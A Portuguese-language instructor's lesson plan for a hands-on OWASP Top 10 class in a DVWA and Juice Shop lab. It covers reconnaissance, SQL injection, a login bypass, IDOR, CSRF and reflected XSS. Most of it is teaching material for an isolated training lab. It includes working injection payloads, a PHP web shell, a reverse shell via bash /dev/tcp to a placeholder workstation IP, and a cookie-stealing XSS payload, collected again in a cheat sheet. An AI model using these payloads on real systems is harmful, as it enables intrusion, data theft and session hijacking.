# AULA — OWASP Top 10 na prática

**Duração:** 3h · **Pré-requisito:** AULA Pivoting · **Cenário:** `web-owasp`

Nas duas aulas passadas a rede era o assunto: uma fronteira que existe, e um
caminho que se ganha. Hoje a rede desaparece do roteiro — um segmento só, sem
segmentação para investigar — e o que sobra é a aplicação, vista de ponta a
ponta: reconhecimento, configuração exposta, e quatro famílias de falha
diferentes. É de propósito: a injeção de comando que abriu a aula de pivoting
não foi sobre rede nenhuma, foi sobre um formulário que confiou demais no que
a turma digitou. Hoje essa mesma ideia aparece em mais seis roupas diferentes.

Hoje também é a primeira vez que a turma usa a `estacao` a sério — não só
como base para abrir o navegador, mas como estação de ataque de verdade
(Kali, com `sqlmap`, `gobuster`, `whatweb`, `nikto`, `hydra`, `nmap` já
instalados). O bloco de reconhecimento existe para isso: mostrar que boa
parte do que a aula descobre não precisa de exploração nenhuma — só de
ferramenta certa e olhar atento.

> **Antes de começar:** suba `web-owasp` você mesmo antes da aula e confirme
> os dois subdomínios (`dvwa-<slug>` e `juice-<slug>`) respondendo, mais o
> passo de setup do DVWA — a mesma etapa da aula de pivoting, e o mesmo erro
> se for esquecida. Confirme também, no terminal da `estacao`, que
> `gobuster dir -u http://dvwa/ -w /usr/share/wordlists/dirb/common.txt -q`
> devolve a lista de diretórios da seção de Reconhecimento abaixo — é a parte
> do roteiro com maior chance de variar entre imagens do DVWA.

**A ideia que a aula precisa deixar plantada:** injeção de comando, injeção
de SQL e XSS não são três bugs diferentes para decorar. São a mesma falha —
confiar em entrada sem checar — aparecendo em três lugares onde o dado
digitado vira código: um comando de sistema, uma consulta ao banco, uma
página no navegador de outra pessoa. E ao lado dessa família inteira existem
falhas que não dependem de injetar nada — bastam configuração ruim e
confiança demais em quem está perguntando.

---

## Mapa de tempo

| Tempo | Bloco | O que acontece |
|---|---|---|
| 0:00 – 0:10 | Abertura | Da rede para a aplicação: o que muda e o que não muda |
| 0:10 – 0:25 | Reconhecimento com o Kali | `whatweb`, `gobuster` e o que a configuração já entrega de graça |
| 0:25 – 0:45 | SQL Injection | A mesma injeção da aula passada, num banco de dados — e um hash de senha de brinde |
| 0:45 – 1:05 | Login sem senha | Bypass de autenticação pela mesma falha |
| 1:05 – 1:10 | Pausa | — |
| 1:10 – 1:35 | A porta que só estava escondida | Controle de acesso quebrado (IDOR / forced browsing) |
| 1:35 – 1:55 | O clique que ninguém pediu | CSRF |
| 1:55 – 2:05 | Pausa | — |
| 2:05 – 2:30 | Upload que vira shell | Design inseguro, e um RCE de verdade |
| 2:30 – 2:50 | O script no navegador do outro | XSS refletido |
| 2:50 – 3:00 | Fechamento | O fio condutor de sete falhas, e o gancho para a próxima |

---

## 0:00 – 0:10 · Abertura

**Objetivo:** deixar claro que hoje muda o alvo, não a lógica — e que hoje a
`estacao` finalmente vira uma estação de ataque de verdade.

> "Nas últimas duas aulas, a pergunta era 'até onde eu alcanço' — rede, rota,
> pivô. Hoje tem só uma rede, sem fronteira nenhuma para descobrir. As duas
> aplicações de hoje estão lado a lado, sem segmentação — de propósito, para
> o assunto ser só a aplicação. Em compensação, hoje vocês têm a caixa de
> ferramentas inteira do Kali na `estacao` — a mesma estação que usaram para
> abrir o navegador nas últimas aulas, só que hoje ela também tem
> `gobuster`, `whatweb`, `sqlmap`, `nikto` e `hydra` instalados."

Peça que subam o lab `web-owasp` e abram o terminal da `estacao`.

> "Lembram do formulário de ping que executava o que vocês digitavam? Hoje
> vocês vão ver essa mesma ideia — confiar demais na entrada — aparecer mais
> algumas vezes, em lugares diferentes. E vão ver também que nem toda falha
> grave precisa de injeção nenhuma. No fim da aula, o exercício é vocês
> nomearem o que é igual e o que é diferente em cada uma."

---

## 0:10 – 0:25 · Reconhecimento com o Kali

**Objetivo:** provar que uma boa parte do que este bloco descobre não exige
explorar nada — só olhar com atenção o que a aplicação já expõe.

No terminal da `estacao`, contra o DVWA (nome interno `dvwa`, mesma rede do
lab):

```bash
whatweb http://dvwa
```

**O que aparece:** `Apache[2.4.25]`, `HTTPServer[Debian Linux]`, e ao seguir
para `/login.php`, o título da página confirma até a versão do próprio DVWA
(`v1.10`). Sem explorar nada ainda, a ferramenta já devolveu servidor,
sistema operacional e versão da aplicação.

> "Guardem esse `Apache 2.4.25`. Ele é de 2016. Daqui a pouco isso vai
> importar."

Agora uma varredura de diretórios — a mesma ideia do `descobrir` das aulas
passadas, só que perguntando por **caminhos**, não por máquinas:

```bash
gobuster dir -u http://dvwa/ -w /usr/share/wordlists/dirb/common.txt -q
```

**O que aparece**, entre outras linhas:

```
config               (Status: 301) [Size: 297] [--> http://dvwa/config/]
docs                 (Status: 301) [Size: 295] [--> http://dvwa/docs/]
php.ini              (Status: 200) [Size: 148]
robots.txt           (Status: 200) [Size: 26]
server-status        (Status: 403) [Size: 292]
.htaccess            (Status: 403) [Size: 288]
```

Duas descobertas valem parar e abrir no navegador (ou com `curl`, direto no
terminal):

**1. `php.ini` está exposto e legível:**

```bash
curl http://dvwa/php.ini
```

```
allow_url_fopen on
allow_url_include on
```

> "Isso é configuração, não bug de código. `allow_url_include` ligado quer
> dizer que, se existir uma inclusão de arquivo em algum lugar da aplicação
> — e existe, é o próprio módulo *File Inclusion* do DVWA — dá para incluir
> um arquivo **de outro servidor**. Ninguém explorou nada ainda; só
> confirmou que a porta está destrancada."

**2. `/config/` tem listagem de diretório ligada, e sobrou um backup:**

```bash
curl http://dvwa/config/
```

Aparece uma listagem com três arquivos, incluindo `config.inc.php.bak`. O
`.php` normal seria **executado** pelo servidor e nunca apareceria como
texto — mas `.bak` não é extensão que o PHP reconhece, então o servidor
entrega o conteúdo cru:

```bash
curl http://dvwa/config/config.inc.php.bak
```

```
$_DVWA[ 'db_user' ]     = 'app';
$_DVWA[ 'db_password' ] = 'vulnerables';
```

> **Nota:** este é o momento central do bloco. Pergunte antes de mostrar:
> "o que vocês acham que sobra num servidor depois de anos de gente
> mexendo?" Backup, arquivo `.old`, `.bak`, `.dist` — e cada um desses,
> sozinho, não é o bug. **O bug é a listagem de diretório ligada**, que
> transforma "alguém esqueceu um arquivo" em "qualquer um encontra o
> arquivo". Sem a listagem, ninguém saberia que `config.inc.php.bak`
> existia.

Feche o bloco nomeando as duas categorias que acabaram de aparecer sem
nenhuma exploração:

> "Vocês não injetaram nada, não adivinharam senha nenhuma. A aplicação
> **entregou** um servidor desatualizado (`Apache 2.4.25`, mais de dez anos)
> e uma credencial de banco de dados, só porque ninguém desligou a listagem
> de diretório nem limpou os arquivos velhos. Isso tem nome: **configuração
> de segurança incorreta**, e a versão antiga do servidor é **uso de
> componentes vulneráveis e desatualizados** — duas categorias do Top 10 que
> não dependem de achar bug nenhum no código."

---

## 0:25 – 0:45 · SQL Injection

**Objetivo:** ver a injeção de comando da aula passada reaparecer, agora
dentro de uma consulta a banco de dados — e sair com uma senha na mão.

Abram `https://dvwa-<slug>.labs.dominio.com`. Se for a primeira vez neste
lab: **Create/Reset Database**, login `admin`/`password`, **DVWA Security**
→ **Low** — os mesmos três passos da aula de pivoting.

Vão ao módulo **SQL Injection**. O campo pede um ID de usuário e devolve
nome e sobrenome. Uso normal primeiro:

```
1
```

Mostra um usuário. Agora a pergunta de sempre:

> "Se esse campo está montando uma consulta ao banco com o número que eu
> digito, o que mais eu posso colocar ali?"

```
1' OR '1'='1
```

**O que acontece:** a página devolve **todos** os usuários cadastrados, não
só o `1`. A condição `'1'='1'` é sempre verdadeira, e a consulta que a
aplicação montou por baixo virou, sem que ela soubesse, "me devolva todo
mundo".

> **Nota:** faça a ponte explícita com a aula passada. Lá, o campo montava
> um comando de shell (`ping <entrada>`); aqui, monta uma consulta SQL
> (`SELECT ... WHERE id = '<entrada>'`). A falha é idêntica — só o
> intérprete do outro lado mudou.

Peça para tentarem descobrir a versão do banco, sem que ninguém explique o
payload antes:

```
1' UNION SELECT user(), version() -- -
```

Se ninguém chegar sozinho, mostre e explique cada parte: o `UNION SELECT`
gruda uma segunda consulta na primeira, e o `-- -` comenta o resto da query
original para ela não quebrar a sintaxe. **O que aparece:**
`app@localhost` e `10.1.26-MariaDB-0+deb9u1` — de novo, um banco de dados de
2018 rodando hoje. Amarre com o bloco anterior: o mesmo `UNION SELECT` que
vazou a versão vaza qualquer coluna que exista:

```
1' UNION SELECT user, password FROM users -- -
```

**O que aparece:** todos os usuários, cada um com um hash no lugar do
sobrenome — `5f4dcc3b5aa765d61d8327deb882cf99` para o `admin`.

> "Reparem: o usuário `smithy` tem **exatamente o mesmo hash** do `admin`.
> O que isso quer dizer sobre a senha dos dois?" — a resposta é que os dois
> usam a mesma senha, e um hash sem sal deixa isso visível na hora. Esse
> hash específico, `5f4dcc3b...`, é MD5 de `password` — tão comum que
> qualquer ferramenta de crack (inclusive o `hashcat` que está na `estacao`)
> já vem com ele pronto. **Isso é falha criptográfica**: não é a senha ser
> fraca, é o algoritmo (MD5, sem sal) não proteger nem senha fraca nem
> forte."

---

## 0:45 – 1:05 · Login sem senha

**Objetivo:** a mesma falha, agora quebrando autenticação em vez de
devolver dados.

Troquem para `https://juice-<slug>.labs.dominio.com`. Sem contar o que vai
acontecer, peçam que abram a tela de login e tentem entrar com qualquer
e-mail e senha inventados — vai falhar, como esperado.

Agora, no campo de **e-mail**, o payload:

```
' OR 1=1--
```

E qualquer coisa no campo de senha.

**O que acontece:** login bem-sucedido — como administrador da loja, sem
saber a senha de ninguém.

> "O que isso quer dizer sobre como a tela de login checa vocês? Ela também
> monta uma consulta — `SELECT * FROM users WHERE email = '<isto>' AND
> password = '<aquilo>'` — e `' OR 1=1--` faz a mesma coisa que fez no campo
> de ID: transforma a condição inteira em 'sempre verdadeiro', e comenta o
> resto. A consulta acha o primeiro usuário da tabela e deixa vocês entrarem
> como ele."

Feche o bloco nomeando a categoria: isto não é mais "vazar dado", é
**autenticação quebrada** — a mesma técnica, injeção, com uma consequência
mais séria.

---

## 1:05 – 1:10 · Pausa

---

## 1:10 – 1:35 · A porta que só estava escondida

**Objetivo:** uma falha que não depende de injetar nada — só de perceber que
"escondido" não é "protegido". E, de quebra, ver os limites do
reconhecimento automatizado do início da aula.

Ainda logados como administrador no Juice Shop, peça que abram o menu do
usuário. Não há link visível para uma área administrativa. Pergunte:

> "Será que essa área não existe, ou só não tem um botão até ela?"

Peça que tentem, direto na barra de endereço:

```
https://juice-<slug>.labs.dominio.com/#/administration
```

**O que acontece:** a página abre — uma listagem completa de usuários
cadastrados, incluindo hashes de senha. Nada foi "hackeado" no sentido de
explorar um bug de código; a rota sempre existiu no site, só não tinha link
apontando para ela.

> **Nota:** esta é a categoria mais fácil de a turma subestimar, porque
> parece "só adivinhar uma URL". É exatamente por isso que vale o tempo:
> **controle de acesso quebrado** é consistentemente a falha mais comum em
> aplicações reais, e boa parte dela é isto — confiar que ninguém vai
> tentar, em vez de checar permissão de verdade no servidor.

Puxe o gancho do bloco de reconhecimento: peça que rodem, na `estacao`,
contra o Juice Shop:

```bash
curl -s -o /dev/null -w "%{http_code}\n" http://juice:3000/administration
curl -s -o /dev/null -w "%{http_code}\n" http://juice:3000/isso-nao-existe-de-jeito-nenhum
```

**O que acontece:** os dois devolvem `200`. **Um caminho real e um caminho
inventado dão exatamente a mesma resposta.** Explique por quê: o Juice Shop
é uma SPA (aplicação de página única) — o roteamento de `/#/administration`
acontece **inteiro no navegador**, em JavaScript; o servidor só entrega a
mesma página `index.html` para qualquer caminho e deixa o Angular decidir o
que mostrar.

> "O `gobuster` do início da aula encontrou `config.inc.php.bak` porque
> aquilo é um arquivo real, no servidor. Aqui não tem arquivo nenhum
> chamado `administration` — a rota existe só na cabeça do navegador. É por
> isso que vocês tiveram que **adivinhar a URL certa**, e não uma ferramenta
> de varredura: contra uma SPA, forçar bruta de diretório no servidor não
> serve para achar rota escondida de cliente."

Se sobrar tempo, mostre a variação de IDOR (*insecure direct object
reference*): abrir o carrinho de outra pessoa trocando o número de um ID na
requisição (visível pelas ferramentas de desenvolvedor do navegador, aba
Network) — mesma categoria, outro disfarce: o servidor devolve o recurso
pedido sem checar se é **seu**.

---

## 1:35 – 1:55 · O clique que ninguém pediu

**Objetivo:** ver uma falha que não precisa de senha roubada nem de banco de
dados — só precisa que a vítima esteja logada e clique em algo.

Voltem ao DVWA, ainda logados como `admin`, módulo **CSRF**. A página pede
nova senha e confirmação — um formulário comum, do tipo que qualquer site de
verdade tem.

> "Antes de mexer no formulário: o que vocês acham que impede um site
> qualquer, que vocês nunca visitaram, de mandar essa mesma troca de senha
> em nome de vocês, só porque o navegador de vocês está com o DVWA aberto
> numa aba?"

Deixe a pergunta no ar. Mostre a URL da própria ação do formulário — ela é
só um `GET` com os campos na própria URL:

```
https://dvwa-<slug>.labs.dominio.com/vulnerabilities/csrf/?password_new=pwned123&password_conf=pwned123&Change=Change#
```

Peça que colem essa URL direto na barra de endereço (em vez de preencher o
formulário) — é exatamente o que aconteceria se alguém clicasse num link
recebido por e-mail ou visse uma imagem escondida (`<img src="...">`) numa
página maliciosa, enquanto já está logado no DVWA.

**O que acontece:** a senha do `admin` muda, sem confirmar a senha antiga e
sem nenhuma pergunta "tem certeza?". Provem fazendo logout e entrando de
novo com `pwned123`.

> "Reparem no que **não** aconteceu: ninguém pediu a senha atual, ninguém
> pediu confirmação por e-mail, e o pedido nem precisou vir de dentro do
> site — bastou o navegador de vocês estar autenticado. Isso é **CSRF**
> (*cross-site request forgery*): o site confia cegamente em qualquer
> requisição que chegue com o cookie de sessão certo, sem checar se foi
> **a pessoa** que pediu ou só o **navegador dela**, enganado por outra
> página."

Feche comparando com os blocos anteriores:

> "SQL Injection e login sem senha atacavam o servidor diretamente. CSRF é
> diferente: o ataque usa **a própria vítima**, já autenticada, como
> intermediária sem ela saber. É a mesma família de 'controle de acesso
> quebrado' do bloco passado — só que aqui quem furou o controle foi o
> próprio navegador da vítima, contra a vontade dela."

---

## 1:55 – 2:05 · Pausa

---

## 2:05 – 2:30 · Upload que vira shell

**Objetivo:** o segundo RCE da aula — desta vez sem digitar comando em
formulário nenhum, só enviando o arquivo errado para o lugar errado.

No **seu computador** (não dentro do lab — é um arquivo que o navegador vai
enviar, então precisa existir fora do container), crie um arquivo de texto
chamado `shell.php` com este conteúdo:

```php
<?php system($_GET['cmd']); ?>
```

No DVWA, módulo **File Upload**. Escolham esse arquivo e enviem.

> "Antes de enviar: o que vocês acham que esse formulário deveria checar
> antes de aceitar um arquivo?"

**O que acontece:** o DVWA aceita, e devolve o caminho exato onde o arquivo
ficou salvo:

```
../../hackable/uploads/shell.php succesfully uploaded!
```

Abram esse caminho no navegador, com um parâmetro a mais:

```
https://dvwa-<slug>.labs.dominio.com/hackable/uploads/shell.php?cmd=whoami
```

**O que acontece:** a página devolve `www-data` — o comando rodou **dentro
do servidor**, exatamente como a injeção de comando da aula passada, só que
desta vez ninguém digitou nada num campo de "ping". O arquivo enviado *é* o
comando.

> **Nota:** esta é a lição do bloco: o formulário de upload não validou
> **o tipo real** do arquivo — só aceitou porque tinha extensão `.php`, e o
> servidor executa qualquer `.php` que exista na pasta, venha de onde vier.
> Isso não é "bug de código" no sentido de uma linha errada; é **design
> inseguro** — o formulário foi desenhado para aceitar upload livre, sem
> pensar no que "aceitar qualquer arquivo numa pasta executável" significa.

Se sobrar tempo, feche com o mesmo golpe de mestre da aula de pivoting — um
shell de verdade, pela mesma porta que a turma já sabe abrir:

```bash
# na estacao, primeiro:
nc -lvnp 4444
```

E, na URL do shell enviado (troque `IP_ESTACAO` pelo endereço mostrado no
`ip addr` da `estacao`):

```
https://dvwa-<slug>.labs.dominio.com/hackable/uploads/shell.php?cmd=bash%20-c%20%27bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2FIP_ESTACAO%2F4444%200%3E%261%27
```

> "É o mesmo `bash -i >& /dev/tcp/...` da aula passada. A porta de entrada
> mudou — lá foi um campo de `ping`, hoje foi um upload — mas o que
> acontece depois de ganhar o terminal é idêntico."

---

## 2:30 – 2:50 · O script no navegador do outro

**Objetivo:** fechar o quarteto de injeção com a única falha do dia que não
ataca o servidor — ataca quem visita a página depois.

Voltem ao DVWA, módulo **XSS (Reflected)**. Campo de nome, uso normal
primeiro:

```
Pedro
```

A página devolve "Hello Pedro". Agora:

```html
<script>alert('oi')</script>
```

**O que acontece:** em vez de mostrar o texto, o navegador **executa** o
script — um alerta aparece na tela. O campo que devia devolver um nome
devolveu código, e o navegador não teve como saber a diferença.

> "Nas falhas anteriores, quem sofria era o servidor — devolvendo dado que
> não devia, deixando entrar quem não devia, ou aceitando um arquivo que não
> devia. Esta é diferente: o alvo agora é **quem vir essa página depois**.
> Se este link fosse mandado para outra pessoa, o `alert` rodaria no
> navegador dela, não no de vocês."

Troque o payload por algo que deixa a consequência mais concreta:

```html
<script>alert(document.cookie)</script>
```

O cookie de sessão aparece na tela. Nomeie sem rodeio: se em vez de um
`alert` esse script mandasse o cookie para um servidor do atacante, seria o
suficiente para assumir a sessão de quem clicou no link — sem senha
nenhuma. E note o paralelo com o bloco de CSRF: os dois abusam de uma vítima
já autenticada; a diferença é que o CSRF forja uma **ação** em nome dela, e
o XSS rouba a **sessão** dela inteira.

---

## 2:50 – 3:00 · Fechamento

**Objetivo:** amarrar as sete falhas — e as duas aulas anteriores — num fio
condutor só.

Escreva a tabela no quadro, e peça que a turma preencha "o que a aplicação
confiou sem checar" em cada linha:

| Falha | Categoria (Top 10) | Onde a entrada virou código / a confiança foi demais |
|---|---|---|
| Injeção de comando (aula passada) | Injeção | comando de shell |
| SQL Injection | Injeção | consulta ao banco |
| Login sem senha | Falha de identificação e autenticação | a mesma injeção, contra o login |
| Controle de acesso quebrado (IDOR) | Controle de acesso quebrado | rota sem checagem de permissão |
| CSRF | Controle de acesso quebrado | ação aceita sem confirmar quem pediu |
| Upload que vira shell | Design inseguro | arquivo aceito sem checar o que é de verdade |
| XSS | Injeção (no cliente) | página HTML no navegador de outra pessoa |
| `config.inc.php.bak` exposto | Configuração de segurança incorreta | backup e listagem de diretório esquecidos |
| Apache/PHP/MariaDB antigos | Componentes vulneráveis e desatualizados | versão nunca atualizada |

> "Quatro dessas têm a mesma raiz: uma entrada virou código em algum
> intérprete — shell, SQL, HTML/JS — porque ninguém checou o que estava
> chegando. Duas são sobre **confiar demais em quem pede** — uma rota sem
> checar permissão, uma ação sem checar se foi a pessoa mesmo. E duas nem
> precisaram de exploração nenhuma: só configuração ruim e software velho,
> encontrados com ferramenta de reconhecimento antes de qualquer ataque
> começar."

Três perguntas de verificação, respondidas em voz alta pela turma:

1. O que a injeção de comando (aula passada), o SQL Injection e o XSS têm
   em comum, tecnicamente?
2. Por que o `gobuster` achou o backup exposto no DVWA, mas não conseguiu
   achar a rota `/administration` do Juice Shop?
3. Qual a diferença entre o que o CSRF rouba e o que o XSS rouba?

**O que fica de fora, e por quê:** o Top 10 tem dez categorias; esta aula
exercita sete. **SSRF** (categoria A10) fica de fora de propósito — provar
SSRF exige uma rede com um serviço alcançável só pelo servidor e não pelo
cliente, exatamente o tipo de fronteira que a aula de Segmentação e a de
Pivoting já cobriram; a rede de hoje é uma só, sem essa fronteira, então
qualquer "demonstração" de SSRF aqui seria só decoração. **Falhas de
integridade de software** e **falhas de log e monitoramento** também não
têm exercício hoje — a primeira depende de pipeline de build, que este
cenário não tem; a segunda é sobre a ausência de alguma coisa (um alerta que
devia ter disparado e não disparou), difícil de tornar visível numa aula de
2h de exploração ativa. Diga isso à turma sem rodeio: eles vão ouvir falar
dessas categorias, só não vão explorá-las hoje.

**Gancho para a próxima aula:**

> "Vocês já exploraram rede, aplicação e agora a maior parte das categorias
> do Top 10. A próxima etapa muda de natureza: em vez de vocês contra o
> cenário, é a turma inteira competindo pelas mesmas flags, com placar ao
> vivo. É o modo CTF."

---

## Apoio ao instrutor

### Payloads e comandos de bolso

```bash
# reconhecimento (estacao)
whatweb http://dvwa
gobuster dir -u http://dvwa/ -w /usr/share/wordlists/dirb/common.txt -q
curl http://dvwa/php.ini
curl http://dvwa/config/config.inc.php.bak
```

```
1' OR '1'='1                              -- DVWA SQLi: devolve todos os usuários
1' UNION SELECT user(), version() -- -    -- DVWA SQLi: vaza versão/usuário do banco
1' UNION SELECT user, password FROM users -- -   -- DVWA SQLi: vaza hash de senha
' OR 1=1--                                -- Juice Shop login: entra como o 1º usuário da tabela
/#/administration                         -- Juice Shop: painel sem link, sem checagem de papel
?password_new=X&password_conf=X&Change=Change#   -- DVWA CSRF: troca senha sem confirmar a atual
<script>alert('oi')</script>              -- DVWA XSS: prova de execução
<script>alert(document.cookie)</script>   -- DVWA XSS: prova de sequestro de sessão
```

```php
<?php system($_GET['cmd']); ?>
```
Payload do File Upload — salve como `shell.php` **no seu computador** antes
da aula, para não perder tempo escrevendo na hora.

### Endereços e credenciais do cenário

| Serviço | Endereço (navegador) | Endereço interno (na `estacao`) | Credenciais |
|---|---|---|---|
| DVWA | `dvwa-<slug>.labs.dominio.com` | `dvwa` (porta 80) | `admin` / `password`, security **Low** |
| Juice Shop | `juice-<slug>.labs.dominio.com` | `juice` (porta 3000) | sem conta inicial — o login é o próprio exercício |

Credencial vazada durante o reconhecimento: banco de dados do DVWA,
`app` / `vulnerables` (achada em `config.inc.php.bak`, não usada
diretamente no resto da aula — é para a turma **ver** que vazou, não para
logar em lugar nenhum com ela). Confirme os subdomínios e o IP da `estacao`
no painel antes de ditar qualquer endereço — o `<slug>` muda por lab.

### Se der errado

**"`gobuster` não acha `config` nem `php.ini`."** Confirme a wordlist exata
(`/usr/share/wordlists/dirb/common.txt`, que vem com o pacote `dirb` na
imagem `atacante`) e rode sem `-q` para ver se está mesmo terminando a
varredura.

**"SQL Injection não devolve nada além do usuário 1."** Confirme o nível de
segurança do DVWA — em Medium/High a entrada é filtrada ou parametrizada e
o payload de hoje não funciona por design.

**"O bypass de login no Juice Shop não funciona."** Confira o payload
exatamente como está escrito, incluindo os dois hífens finais (`--`) — sem
eles a consulta original não é comentada e quebra por erro de sintaxe em
vez de retornar verdadeiro.

**"`/#/administration` dá página em branco."** É esperado se ninguém
estiver logado — algumas versões do Juice Shop exigem sessão ativa (mesmo
que de um usuário comum) para a rota responder. Confirme login feito antes.

**"A URL do CSRF não muda a senha."** Confirme que a aba está mesmo logada
como `admin` no DVWA antes de colar a URL — a troca de senha via CSRF ainda
depende do cookie de sessão existir, só não depende de confirmar a senha
antiga.

**"O upload do `shell.php` é recusado."** Confirme o nível de segurança em
Low — em Medium/High o DVWA passa a checar a extensão de verdade. Confirme
também que o arquivo tem exatamente o conteúdo do payload, sem a imagem
falsa que outras variações do exercício pedem.

**"`?cmd=whoami` não executa nada, só mostra o PHP como texto."** O upload
provavelmente caiu como `.txt` ou teve a extensão trocada — confira a
mensagem exata que o DVWA devolveu após o envio; ela mostra o caminho e o
nome reais do arquivo salvo.

**"O `alert` do XSS não aparece."** Alguns navegadores bloqueiam pop-ups
repetidos na mesma aba — trocar de aba ou usar `document.cookie` já
embutido num `console.log` visível no DevTools contorna sem perder o
argumento pedagógico.

### O que costuma dar errado na condução

- **Pular o reconhecimento e ir direto para os exploits.** É tentador,
  porque "achar um backup exposto" parece menos empolgante que um SQL
  Injection — mas é o bloco que planta a ideia de que boa parte de um
  ataque real começa sem explorar nada.
- **Pular o uso normal de cada campo antes do payload.** Sem ver o
  comportamento esperado primeiro, a turma não percebe *o que* foi
  sequestrado.
- **Não fechar o paralelo com a aula de pivoting no início.** É o que dá
  sentido a gastar tempo numa injeção "só de banco de dados" — sem o
  gancho, parece assunto novo em vez de continuação.
- **Deixar controle de acesso quebrado parecer "sorte de adivinhar a
  URL".** Reforce, com o teste de `gobuster` contra o Juice Shop, que uma
  SPA não se varre como um site comum — e que em qualquer aplicação real,
  rotas de servidor (ao contrário de rotas de cliente) são adivinhadas por
  ferramentas automatizadas em minutos.
- **Deixar o CSRF parecer "só um link estranho".** O ponto central é que a
  vítima nem precisa clicar num formulário — precisa só estar logada e
  visitar qualquer página que dispare a requisição por conta própria (um
  `<img>`, por exemplo). Diga isso com todas as letras.
- **Esquecer de avisar que o `shell.php` precisa existir fora do lab.** É
  o único payload da aula que o aluno cria no próprio computador, não
  dentro de um terminal do cenário — e isso confunde quem já se acostumou a
  fazer tudo de dentro da `estacao`.
